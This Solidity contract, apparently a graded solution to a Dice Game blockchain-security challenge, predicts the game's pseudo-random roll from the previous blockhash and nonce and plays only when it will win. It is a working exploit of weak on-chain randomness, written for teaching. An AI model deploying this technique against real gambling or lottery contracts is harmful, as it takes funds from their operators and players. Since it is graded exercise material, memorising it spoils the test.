pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    error TransferFailed();

    //////////////////////
    /// State Variables //
    //////////////////////
    
    DiceGame public diceGame;

    ///////////////////
    /// Constructor ///
    ///////////////////
    
    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 balance = address(this).balance;
        if (_amount > balance) revert InsufficientBalance(_amount, balance);

        (bool sent, ) = payable(_addr).call{ value: _amount }("");
        if (!sent) revert TransferFailed();
    }

    function riggedRoll() external {
        if (address(this).balance < 0.002 ether) {
            revert NotEnoughETH(0.002 ether, address(this).balance);
        }

        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;

        console.log("\t", "   Rigged Roll:", roll);

        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: 0.002 ether }();
    }

    receive() external payable {}
}
